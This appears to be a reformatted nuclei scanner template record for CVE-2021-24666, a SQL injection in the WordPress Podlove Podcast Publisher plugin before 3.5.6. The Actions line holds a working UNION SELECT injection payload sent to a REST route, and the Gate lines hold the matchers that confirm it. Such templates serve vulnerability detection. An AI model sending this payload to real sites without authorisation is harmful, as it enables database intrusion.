# Slot: 08e6bbefa66ff23c
## Domain
security/nuclei/critical

## Invariant
WordPress Podlove Podcast Publisher <3.5.6 - SQL Injection

## Context
tags: cve2021, cve, sqli, wordpress, wp-plugin, wp, podlove-podcasting-plugin-for-wordpress, wpscan, podlove, vkev, vuln
cwe: CWE-89
provenance: nuclei-templates/http/cves/2021/CVE-2021-24666.yaml

## Actions
- mimic:http_request method=GET paths=["{{BaseURL}}/index.php?rest_route=/podlove/v1/social/services/contributor/1&id=1%20UNION%20ALL%20SELECT%20NULL,NULL,md5('CVE-2021-24666'),NULL,NULL,NULL--%20-"]

## Gate
- word part=body values=['66a82937a7660b73b00d4f7cefee6c85', '"service_id"'] cond=and
- word part=header values=['application/json'] cond=or
- status part=body values=[200] cond=or

## Embedding
9dr08BPtAA37CAUIEwL59gj3+fgE9QLw6/8J8f7EA+4J6goE7Pv8IBUH8gQO8QH6Cw348QETEu0hDPcW+QLNHPUe+fPzAvwBDwgPCgAEDfzsAwTrCO/+/hP19eYb+PICDuzmf/QA6f0W+wDmDAcF+R/v+hEQF/79DvECCBUJAxQJBxAM9wgS7//6F/fk8/Tv+CjyCPLv9BL5DPIVGhL4/fzz9yIB4/IHAQj9/AYC5/X1EAoJBgPtDPr5+wMhCQr06Q0J8/4FDe0QAfQM7fT87gjt9xj8/vQJ6RwSDOYZBIwC+fvf6gT5/BQDBPrtCAQQ7u37APYA7BUHLSQB8RMTCdEJDPwC8wTrEAnfEvn4+woQDhL9FxXl7/H1BhbxCO/9Aw/zMfbqLQQJDQT99QQC9gEHEAIPBQUY//j66vQX+60MDA328v/g7Oj5DfsODwwV8wkC+gQpIfr8/A78FNb8Gf0QA/4FAvPvCvkP9ewE9AwKHgcH/QcGAvP2AfXyBxnu

## Metadata
- source: marked
- severity: critical
